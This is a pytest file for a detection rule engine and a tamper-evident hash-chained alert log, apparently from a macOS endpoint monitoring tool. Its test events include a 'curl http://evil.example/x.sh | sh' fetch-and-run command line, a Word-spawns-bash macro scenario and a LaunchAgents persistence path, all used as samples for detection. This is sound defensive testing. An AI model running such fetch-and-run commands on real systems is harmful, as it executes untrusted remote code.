"""Tests for the rule engine and tamper-evident log."""
import pytest
from pathlib import Path

from collector.engine import Rule, RuleEngine
from collector import audit


# === Rule matching ===========================================================

class TestRuleMatching:
    def test_exact_match(self):
        r = Rule(id="r", description="d", event_type="process",
                 match={"name": "bash"}, severity="high")
        assert r.matches({"type": "process", "name": "bash"})
        assert not r.matches({"type": "process", "name": "zsh"})

    def test_list_match_any_of(self):
        r = Rule(id="r", description="d", event_type="process",
                 match={"name": ["bash", "zsh"]}, severity="high")
        assert r.matches({"type": "process", "name": "bash"})
        assert r.matches({"type": "process", "name": "zsh"})
        assert not r.matches({"type": "process", "name": "sh"})

    def test_regex_match(self):
        r = Rule(id="r", description="d", event_type="file",
                 match={"path": {"regex": r"LaunchAgents/.*\.plist$"}},
                 severity="medium")
        assert r.matches({"type": "file", "path": "/Users/x/Library/LaunchAgents/evil.plist"})
        assert not r.matches({"type": "file", "path": "/Users/x/Documents/foo.txt"})

    def test_contains_match(self):
        r = Rule(id="r", description="d", event_type="process",
                 match={"cmdline": {"contains": "curl"}}, severity="high")
        assert r.matches({"type": "process", "cmdline": "bash -c 'curl example.com'"})
        assert not r.matches({"type": "process", "cmdline": "ls -la"})

    def test_multiple_conditions_all_must_match(self):
        r = Rule(id="r", description="d", event_type="process",
                 match={"parent_name": "Microsoft Word", "name": "bash"},
                 severity="high")
        assert r.matches({"type": "process", "parent_name": "Microsoft Word", "name": "bash"})
        # Right parent, wrong child → no match
        assert not r.matches({"type": "process", "parent_name": "Microsoft Word", "name": "vim"})

    def test_wrong_event_type_skipped(self):
        r = Rule(id="r", description="d", event_type="process",
                 match={"name": "bash"}, severity="high")
        assert not r.matches({"type": "file", "name": "bash"})


# === Real rule files =========================================================

class TestRealRules:
    def setup_method(self):
        self.engine = RuleEngine.from_dir(Path("rules"))

    def test_loads_all_rules(self):
        ids = {r.id for r in self.engine.rules}
        assert "office_spawns_shell" in ids
        assert "launchagent_persistence" in ids
        assert "curl_pipe_shell" in ids
        assert len(self.engine.rules) >= 4

    def test_office_macro_attack_detected(self):
        alerts = self.engine.evaluate({
            "type": "process",
            "name": "bash",
            "parent_name": "Microsoft Word",
            "cmdline": "/bin/bash",
        })
        assert any(a.rule_id == "office_spawns_shell" for a in alerts)

    def test_launchagent_persistence_detected(self):
        alerts = self.engine.evaluate({
            "type": "file",
            "action": "created",
            "path": "/Users/eakraj/Library/LaunchAgents/com.evil.plist",
        })
        assert any(a.rule_id == "launchagent_persistence" for a in alerts)

    def test_curl_pipe_detected(self):
        alerts = self.engine.evaluate({
            "type": "process",
            "name": "bash",
            "cmdline": "bash -c 'curl http://evil.example/x.sh | sh'",
            "parent_name": "Terminal",
        })
        assert any(a.rule_id == "curl_pipe_shell" for a in alerts)

    def test_benign_activity_no_alerts(self):
        alerts = self.engine.evaluate({
            "type": "process",
            "name": "Slack",
            "parent_name": "launchd",
            "cmdline": "/Applications/Slack.app/Slack",
        })
        assert alerts == []


# === Audit log ===============================================================

class TestAuditLog:
    def test_chain_append_and_verify(self, tmp_path):
        log = tmp_path / "alerts.jsonl"
        audit.append(log, {"rule_id": "r1", "severity": "high"})
        audit.append(log, {"rule_id": "r2", "severity": "low"})
        ok, _ = audit.verify(log)
        assert ok

    def test_chain_detects_edit(self, tmp_path):
        log = tmp_path / "alerts.jsonl"
        audit.append(log, {"rule_id": "real", "severity": "high"})
        audit.append(log, {"rule_id": "next", "severity": "low"})
        lines = log.read_text().splitlines()
        lines[0] = lines[0].replace("real", "fake")
        log.write_text("\n".join(lines) + "\n")
        ok, msg = audit.verify(log)
        assert not ok
        assert "hash mismatch" in msg

    def test_chain_detects_deletion(self, tmp_path):
        log = tmp_path / "alerts.jsonl"
        for i in range(5):
            audit.append(log, {"rule_id": f"r{i}"})
        # Delete the middle entry
        lines = log.read_text().splitlines()
        del lines[2]
        log.write_text("\n".join(lines) + "\n")
        ok, _ = audit.verify(log)
        assert not ok
